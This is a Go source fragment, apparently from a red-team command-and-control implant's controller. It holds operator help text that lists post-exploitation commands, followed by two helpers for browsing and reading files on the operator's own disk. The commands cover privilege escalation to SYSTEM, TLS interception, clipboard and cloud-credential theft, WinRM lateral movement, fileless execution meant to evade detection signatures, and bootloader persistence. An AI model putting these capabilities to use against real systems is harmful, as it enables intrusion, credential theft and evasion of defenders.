		helpLine("dllhunt [--target x] [--verify-load]", "Windows DLL-hijack hunt: phantom/search-order/side-load/.local/PATH/AppInit/AppCert, attacker-relative ACLs, real KnownDLLs hive, HijackLibs correlation")
		helpSub("Options:", "--target <path|name> --only <kinds> --lpe-only --verify-load --scope <dirs> --max-findings N --max-files N --timeout 90s --json  (read-only unless --verify-load, which writes a probe DLL transiently)")
		helpSub("Options:", "scan [--json] [--category c] [--max n] (read-only) · exploit <id> [--cmd '<command>']  (CVE PoCs reported, not shipped)")
		helpLine("getsystem <detect|selftest|run>", "Windows priv-esc to SYSTEM via the Potato named-pipe impersonation half (in-tree BOF). Coercion (spooler/DCOM/EFSRPC) is operator-supplied, NOT built in")
		helpSub("Options:", "detect (read-only) · selftest (prove the primitive on the target) · run --pipe <name> [--cmd '<command>'] [--timeout <sec>]  (Windows x64)")
		helpLine("intercept start <lib> -- <cmd>", "On-demand TLS intercept+tamper: LD_PRELOAD capture lib hooks in-process SSL_read/write → plaintext streams to the controller viewer (Tools ▾)")
		helpLine("proxy start --scope host,cidr", "On-target loopback forward MITM proxy → flows stream into the SAME intercept viewer; default HTTP-MITM + HTTPS blind-tunnel, --allow-decrypt mints leaf certs (CA opt-in)")
		helpSub("Options:", "start <lib-name|sha> -- <target-cmd…> · stop · status  (Linux fileless memfd, macOS .dylib drop; NOT baked in — rides signed armory; only procs you launch; Windows/Schannel=rest-gap)")
		helpLine("logtap start [uls|jrn|etw|file]", "Stream host telemetry (Windows ETW · macOS Unified Logging · Linux journald · or 'file --path' = tail any log file where there's no journald/ETW) to the Log Explorer (Tools ▾); creds/hashes/IOCs/threat-intel auto-marked into a filterable Findings panel")
		helpLine("clipboard <get|monitor|stop>", "Read the target clipboard once (get) or stream every change to the operator (monitor); Windows also captures CF_DIB images (T1115)")
		helpSub("Options:", "start [source] --predicate P (macOS) · --providers a,b (ETW) · --unit u (journald) · --since S · stop · status  (collector exec/ETW session observable; most ETW providers need admin; marking is controller-side)")
		helpLine("cloud [aws|azure|k8s] [json]", "Cloud post-ex: IMDS role creds→STS/SecretsManager, MSI token→KeyVault, in-cluster SA→API enum. No cloud CLIs on target")
		helpSub("Options:", "--keyvault <url> --region <r> --dump-secrets (⚠ loud: reads secret VALUES; bare = auto-detect + read-only)")
		helpLine("ldap <host> <user> <pass|nthash|-env>", "Read-only AD enum: kerberoastable/AS-REP/delegation/trusts/LAPS (identify-only).")
		helpSub("Options:", "--domain --base-dn --ldaps --starttls --insecure --simple-bind --port | selectors: --kerberoast --asrep --delegation --trusts --laps  (-env reads $RD_SMB_CRED)")
		helpLine("winrm <host> <user> <pass|-env> [flags] <cmd…>", "WinRM remote exec (SMB-less lateral movement; NTLMv2). ⚠ active.")
		helpSub("Options:", "--shell cmd|powershell --https --port --insecure --basic --domain --timeout --  (-env reads $RD_SMB_CRED; PtH/Kerberos/WMI are rest-gaps)")
		helpLine("wql <host> <user> <pass|-env> <name|--raw>", "WMI/WQL looting & recon over WinRM — canned queries + raw WQL. ⚠ active, read-only.")
		helpSub("Options:", "wql list (catalog) | --namespace N --format json|list|table|csv|count --https --port --insecure --basic --domain --timeout  (-env reads $RD_SMB_CRED; DCOM transport is a rest-gap)")
		helpLine("run <command> [args…]", "One-shot OS shell exec on the agent (~30s / 1 MiB caps). Explicit — bypasses module-name shadowing")
		helpSub("Note:", "no interactive PTY (store-and-forward); interactive/reverse-shell attempts trigger an OpSec warning. Pivot via socks for interactive")
		helpSub("run --bof <prog> [args]", "Quieter tree: direct execve, no /bin/sh parent, no sh -c artifact. In-memory BOF on linux+cgo, else native direct-exec fallback (same tree; labeled). Any build; still a child process")
		helpSub("run --reflect [--as name] [--method memfd|tmpfile|keyring] <local-image> [args]", "Louder + fileless, cross-platform by magic (T1620): ships an operator-local image, runs it from memory — nothing on target disk. Linux ELF → memfd exec (default) | --method tmpfile (O_TMPFILE anon inode on a real fs → bypasses the memfd: Elastic/Falco signature; Linux ghosting) | --method keyring (stage in kernel keyring, then exec); Windows PE (EXE/DLL, amd64) → in-process reflective load from unbacked RX (bof.RunPE)")
		helpLine("persist install|remove|reconfigure|discover|ledger|verify-callback|adopt|catalogue|probe|status", "Catalogue-driven host persistence + teardown ledger (probe/status = legacy one-technique-per-OS check)")
		helpLine("bootstage status|deploy|restore", "Stage a signed bootloader payload on the ESP — pre-OS-boot persistence (T1542.003); Linux/UEFI/root, disk-persistent")
		helpLine("morph [verify] <path> <sig>", "Hot-swap implant with a signed variant, re-exec in place (Module I)")
		helpLine("retime [flags]", "Re-time the live HTTPS beacon without a restart (bare = show current cadence)")
		helpLine("reident [flags]", "Hot-swap the live HTTPS beacon identity — UA/uTLS-hello/headers (bare = show current identity)")
		helpSub("Flags:", "--poll-min --poll-max --poll-jitter --jitter-sigma --jitter-max --jitter-burst on|off --work-hours 9-17 --sleep-hours 23-7")
		helpLine("socks start|stop|status", "SOCKS5 proxy through this peer")
		helpLine("rly deliver|status|close|step", "Deliver the relay transport to THIS host as a sibling process (scope-gated; a second process is the loudest artefact this feature has)")
		helpSub("Guided:", "rly step — four decisions in order (peer, signaling channel, lifetime posture, preset), each with the reason it matters; one per invocation, runs nothing, refuses on a kit that cannot carry the transport and names the delivery route instead")
		helpSub("Options:", "deliver --from <operator-path> | --kit <path-on-host>, --scope <csv> (MANDATORY, default-deny), --as <argv0>, --arg <sibling-flag>  (needs the PSK in the agent's $MESH_PSK; never on argv)")
		helpLine("tunnel deploy|status", "Ligolo-IWA tunnel via Chrome CDP")
		helpLine("notes [text|clear]", "Annotate the selected peer (controller-side)")
		fmt.Println()

		helpLine("bof <file.o> [entry] [args]", "Execute COFF BOF (Beacon API); `-- <typed args>` to pack (z:i:s:b64:file:)")
		helpLine("bof list", "List the peer's deployable BOFs + live cache/transfer state")
		helpLine("bof-preload <b64>", "Cache a BOF in memory (AES-GCM), returns id [Module S]")
		helpLine("bof-run <id> [entry] [b64args]", "Run a cached BOF by id, no re-transfer [Module S]")
		helpLine("bof-list", "List cached BOFs (id + size) [Module S]")
		helpLine("bof-flush", "Scrub + re-key the in-memory BOF cache [Module S]")
		helpLine("busybof list", "List embedded BusyBOF tools (64 tools)")
		helpLine("bf-<tool> [args]", "Run BusyBOF tool (bf-ls, bf-ps, bf-cat...)")
		helpLine("armory exec <name> [args]", "Execute BOF from armory; `-- <typed args>` to pack")
		fmt.Println()

		helpLine("kill", "Graceful shutdown of agent")
		helpLine("purge", "Remove persistence + binary + terminate")
		helpLine("background, back", "Deselect peer")
		helpLine("clear, cls", "Clear terminal screen")
		helpLine("help", "Show this help")
		fmt.Println()
	}
}

// controllerFSNode is the sentinel node ID the File Browser uses to target the
// controller's (operator's) own local filesystem instead of a mesh peer. The
// controller serves these requests directly — no signed mesh command — because
// it already has direct access to that filesystem. It is surfaced in the UI as
// a gold, crowned entry.
const controllerFSNode = "__controller__"

type ctrlLsEntry struct {
	Name        string `json:"name"`
	Size        int64  `json:"size"`
	Modified    string `json:"modified"`
	IsDir       bool   `json:"isDir"`
	Permissions string `json:"permissions"`
}

type ctrlLsResult struct {
	Path    string        `json:"path"`
	Entries []ctrlLsEntry `json:"entries"`
}

// localLs lists a directory on the controller's own filesystem, producing the
// exact JSON shape the peer "lsjson" command returns (see pkg/command/lsjson.go)
// so the File Browser renders it identically.
func localLs(p string) (ctrlLsResult, error) {
	if strings.TrimSpace(p) == "" {
		p = "."
	}
	abs, err := filepath.Abs(p)
	if err != nil {
		return ctrlLsResult{}, err
	}
	entries, err := os.ReadDir(abs)
	if err != nil {
		return ctrlLsResult{}, err
	}
	res := ctrlLsResult{Path: abs, Entries: make([]ctrlLsEntry, 0, len(entries))}
	for _, e := range entries {
		row := ctrlLsEntry{Name: e.Name(), IsDir: e.IsDir()}
		if info, ierr := e.Info(); ierr == nil {
			row.Size = info.Size()
			row.Modified = info.ModTime().Format("2006-01-02 15:04")
			row.Permissions = info.Mode().String()
			if info.IsDir() {
				row.Size = 0
			}
		}
		res.Entries = append(res.Entries, row)
	}
	return res, nil
}

// ctrlPeekResult mirrors command.PeekResult so the File Browser gets an
// identical JSON shape whether the bytes came from a peer's "peek" command or
// from the controller's own filesystem.
type ctrlPeekResult struct {
	Path   string `json:"path"`
	Size   int64  `json:"size"`
	Read   int    `json:"read"`
	EOF    bool   `json:"eof"`
	Base64 string `json:"b64"`
}

// localPeek reads a bounded prefix of a file on the controller's own filesystem.
// This is the free, zero-mesh-traffic path used for the Controller (operator)
// node — no canary risk beyond touching the operator's own disk.
func localPeek(p string, n int) (ctrlPeekResult, error) {
	if n <= 0 {
		n = 4096
	}
	if n > 64*1024 {
		n = 64 * 1024
	}
	info, err := os.Stat(p)
	if err != nil {
		return ctrlPeekResult{}, err
	}
	if info.IsDir() {
		return ctrlPeekResult{}, fmt.Errorf("%s is a directory", p)
	}
	f, err := os.Open(p)
	if err != nil {
		return ctrlPeekResult{}, err
	}
	defer f.Close()
	buf := make([]byte, n)
	read, err := io.ReadFull(f, buf)
	if err != nil && err != io.EOF && err != io.ErrUnexpectedEOF {
		return ctrlPeekResult{}, err
	}
	buf = buf[:read]
	return ctrlPeekResult{
		Path:   p,
		Size:   info.Size(),
		Read:   read,
		EOF:    int64(read) >= info.Size(),
		Base64: base64.StdEncoding.EncodeToString(buf),
	}, nil
}
